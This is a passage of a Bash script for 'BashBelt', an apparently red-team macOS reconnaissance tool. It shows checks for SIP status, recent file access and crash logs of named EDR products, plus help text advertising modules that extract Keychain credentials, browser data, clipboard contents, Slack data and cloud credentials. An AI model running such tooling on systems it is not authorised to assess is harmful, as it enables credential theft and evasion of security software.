    log_to_file "$module" "${YELLOW}==> Checking System Integrity Protection (SIP) Status:${NC}"

    sip_status=$(csrutil status | grep -i "status" | awk '{print $NF}')
    
    if [[ "$sip_status" == "enabled." ]]; then
        log_to_file "$module" "${GREEN}[+] SIP is enabled${NC}"
    else
        log_to_file "$module" "${RED}[-] SIP is disabled! This machine is vulnerable to rootkits.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_crash_logs() {
    local module="crash_logs"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Checking for Recent Crash Logs:${NC}"

    log_to_file "$module" "${GREEN}[+] Checking crash reports for security tools...${NC}"
    
    crash_reports=$(ls -lt ~/Library/Logs/DiagnosticReports | grep -E "falcon|cb|xagt|sentinel|eset|fireeye|jamf" | head -n 10)

    if [[ -n "$crash_reports" ]]; then
        log_to_file "$module" "${GREEN}[+] Found potential security tool crashes:${NC}"
        log_to_file "$module" "$crash_reports"
    else
        log_to_file "$module" "${RED}[-] No recent security tool crashes found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_recent_file_access() {
    local module="recent_file_access"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Checking for Recent File Access via Unified Logging:${NC}"

    # Create timestamp for 2 hours ago in format "YYYY-MM-DD HH:MM:SS"
    local start_time
    if [[ "$(uname)" == "Darwin" ]]; then
        start_time=$(date -v-2H +'%Y-%m-%d %H:%M:%S')
    else
        # Fallback for systems without -v flag
        start_time=$(date -d "2 hours ago" +'%Y-%m-%d %H:%M:%S' 2>/dev/null || date +'%Y-%m-%d %H:%M:%S')
    fi

    log collect --output /tmp/logarchive.logarchive --start "$start_time" 2>/dev/null
    if [[ -d "/tmp/logarchive.logarchive" ]]; then
        log_to_file "$module" "${GREEN}[+] Extracting file access logs from the last 2 hours...${NC}"
        log show --predicate 'eventMessage CONTAINS "file open"' --source --style compact --start "$start_time" "/tmp/logarchive.logarchive" 2>/dev/null | head -n 100 | while read -r line; do
            log_to_file "$module" "$line"
        done
        
        # Clean up log archive
        rm -rf "/tmp/logarchive.logarchive" 2>/dev/null
    else
        log_to_file "$module" "${RED}[-] Unable to access log archive.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

show_help() {
    print_banner
    echo -e "${GREEN}DESCRIPTION${NC}
  BashBelt - A comprehensive macOS reconnaissance tool for security professionals.
  Inspired by Cedowens' SwiftBelt, rewritten in Bash for better portability.

${GREEN}USAGE${NC}
  ${YELLOW}./bashbelt.sh${NC}                  Run all checks and save results to timestamped logs
  ${YELLOW}./bashbelt.sh [module]${NC}         Run a specific check module
  ${YELLOW}./bashbelt.sh --help${NC}           Display this help information

${GREEN}OPTIONS${NC}
  ${YELLOW}-h, --help${NC}                  Show this help message and exit
  ${YELLOW}--version${NC}                   Show version information
  ${YELLOW}--list-modules${NC}              List all available check modules
  ${YELLOW}--output-dir=DIR${NC}            Specify custom output directory (default: timestamped folder)
  ${YELLOW}--quiet${NC}                     Reduce console output (logs still saved to files)

${GREEN}AVAILABLE MODULES${NC}
  ${YELLOW}fda${NC}                         Check Full Disk Access permissions
  ${YELLOW}security_tools${NC}              Detect security, EDR, and monitoring tools
  ${YELLOW}system_info${NC}                 Gather system information (OS version, hardware, networks)
  ${YELLOW}screen_lock${NC}                 Check if screen is currently locked
  ${YELLOW}running_apps${NC}                List all running applications
  ${YELLOW}tcc_accessibility${NC}           Check TCC accessibility permissions
  ${YELLOW}tcc_permissions${NC}             Extract detailed TCC permissions (camera, mic, screen recording)
  ${YELLOW}local_users${NC}                 List local user accounts
  ${YELLOW}browser_history${NC}             Extract browser history (Safari, Chrome, Firefox)
  ${YELLOW}chrome_bookmarks${NC}            Extract Chrome bookmarks
  ${YELLOW}chrome_usernames${NC}            Extract saved usernames from Chrome
  ${YELLOW}clipboard_history${NC}           Dump clipboard contents and history
  ${YELLOW}credentials${NC}                 Search for SSH, AWS, Azure, GCP credentials
  ${YELLOW}keychain${NC}                    Extract credentials from macOS Keychain
  ${YELLOW}unsaved_textedit_docs${NC}       Find unsaved TextEdit documents
  ${YELLOW}sticky_notes${NC}                Extract Sticky Notes content (modern)
  ${YELLOW}stickies${NC}                    Extract Stickies content (legacy)
  ${YELLOW}shell_history${NC}               Extract command history from shells
  ${YELLOW}slack_data${NC}                  Extract Slack workspace data
  ${YELLOW}persistence${NC}                 Identify persistence mechanisms
  ${YELLOW}adv_persistence${NC}             Check for advanced persistence mechanisms
  ${YELLOW}universal_access_auth${NC}       Check universal access authorization settings
  ${YELLOW}jupyter_history${NC}             Extract command history from Jupyter/iPython
  ${YELLOW}adv_domain_mdm${NC}              Detailed Active Directory and MDM checks
  ${YELLOW}icloud_apple_id${NC}             Check for iCloud and Apple ID information
  ${YELLOW}usb_devices${NC}                 USB and external device reconnaissance
  ${YELLOW}processes${NC}                   Enumerate running processes
  ${YELLOW}sudo_users${NC}                  Check users with sudo access
  ${YELLOW}crash_logs${NC}                  Look for security-related crash logs
  ${YELLOW}recent_file_access${NC}          Check recent file access via macOS Unified Logging
  ${YELLOW}sip${NC}                         Check System Integrity Protection (SIP) status

${GREEN}EXAMPLES${NC}
  Run all checks:
    ${YELLOW}./bashbelt.sh${NC}

  Check only for credentials:
    ${YELLOW}./bashbelt.sh credentials${NC}

  Run multiple specific checks:
    ${YELLOW}./bashbelt.sh fda keychain icloud_apple_id${NC}

${GREEN}OUTPUT${NC}
  Results are saved to ${YELLOW}./bashbelt_results_TIMESTAMP/logs/${NC} 
  Each module creates its own log file for easy reference."
}
# Parse command line arguments
parse_args() {
    # Check for help flag first
    for arg in "$@"; do
        if [[ "$arg" == "-h" || "$arg" == "--help" ]]; then
            show_help
            exit 0
        elif [[ "$arg" == "--version" ]]; then
            echo -e "${GREEN}BashBelt version ${VERSION}${NC}"
            exit 0
        elif [[ "$arg" == "--list-modules" ]]; then
            list_modules
            exit 0
        elif [[ "$arg" == "--quiet" ]]; then
            QUIET_MODE=true
        elif [[ "$arg" =~ --output-dir=(.*) ]]; then
            OUTPUT_DIR="${BASH_REMATCH[1]}"
            LOG_DIR="$OUTPUT_DIR/logs"
        fi
    done
    
    # Process module arguments
    MODULES=()
    for arg in "$@"; do
        # Skip option arguments
        if [[ "$arg" == -* ]]; then
            continue
        fi
        
        # Check if it's a valid module
        if declare -f "check_$arg" > /dev/null; then
            MODULES+=("$arg")
        else
            echo -e "${RED}[-] Unknown module: $arg${NC}"
            echo -e "${YELLOW}[*] Use --list-modules to see available modules${NC}"
            exit 1
        fi
    done
}
list_modules() {
    echo -e "${GREEN}Available BashBelt Modules:${NC}"

    # Define descriptions as an array with proper quoting
    local descriptions=(
        "fda:Check for Full Disk Access permissions"
        "security_tools:Detect security, EDR, and monitoring tools"
        "system_info:Gather system information \(OS version, hardware, networks\)"
        "screen_lock:Check if screen is currently locked"
        "running_apps:List all running applications"
        "tcc_accessibility:Check TCC accessibility permissions"
        "local_users:List local user accounts"
        "browser_history:Extract browser history \(Safari, Chrome, Firefox\)"
        "chrome_bookmarks:Extract Chrome bookmarks"
        "chrome_usernames:Extract saved usernames from Chrome"
        "clipboard_history:Dump clipboard contents and history"
        "credentials:Search for SSH, AWS, Azure, GCP credentials"
        "unsaved_textedit_docs:Find unsaved TextEdit documents"
        "sticky_notes:Extract Sticky Notes content \(modern\)"
        "stickies:Extract legacy Stickies content"
        "shell_history:Extract command history from shells"
        "slack_data:Extract Slack workspace data"
        "persistence:Identify persistence mechanisms"
        "universal_access_auth:Check universal access authorization settings"
        "jupyter_history:Extract command history from Jupyter/iPython"
        "keychain:Extract credentials from macOS Keychain"
        "adv_domain_mdm:Detailed Active Directory and MDM checks"
        "tcc_permissions:Extract detailed TCC permissions"
        "icloud_apple_id:Check for iCloud and Apple ID information"
        "usb_devices:USB and external device reconnaissance"
        "adv_persistence:Check for advanced persistence mechanisms"
        "processes:Enumerate running processes"
        "sudo_users:Check users with sudo access"
        "crash_logs:Look for security-related crash logs"
        "recent_file_access:Check recent file access via macOS Unified Logging"
        "sip:Check System Integrity Protection \(SIP\) status"
    )

    for item in "${descriptions[@]}"; do
        IFS=':' read -r module description <<< "$item"
        printf "  ${YELLOW}%-25s${NC} %s\n" "$module" "$description"
    done
}
# Main function to run everything
main() {
    print_banner
    echo -e "${GREEN}[+] Running $SCRIPT_NAME v$VERSION${NC}"

    # Call argument parser
    parse_args "$@"

    setup_logging

    if [[ ${#MODULES[@]} -gt 0 ]]; then
        echo -e "${GREEN}[+] Running ${#MODULES[@]} selected modules${NC}"
        for module in "${MODULES[@]}"; do
            "check_$module"
        done
    else
        echo -e "${GREEN}[+] Running all checks${NC}"
        check_fda
        check_keychain
        check_icloud_apple_id
        check_security_tools
        check_usb_devices
        check_system_info
        check_adv_domain_mdm
        check_screen_lock
        check_running_apps
        check_tcc_accessibility
        check_tcc_permissions
        check_local_users
        check_browser_history
        check_chrome_bookmarks
        check_chrome_usernames
        check_clipboard_history
        check_credentials
        check_unsaved_textedit_docs
        check_sticky_notes
        check_stickies
        check_shell_history
        check_slack_data
        check_persistence
        check_adv_persistence
        check_universal_access_auth
        check_jupyter_history
        check_sudo_users
        check_crash_logs
        check_recent_file_access
        #check_sip
        #check_suid_sgid
    fi

    echo -e "${GREEN}[+] All checks complete. Results saved to: $LOG_DIR${NC}"
}
main "$@"
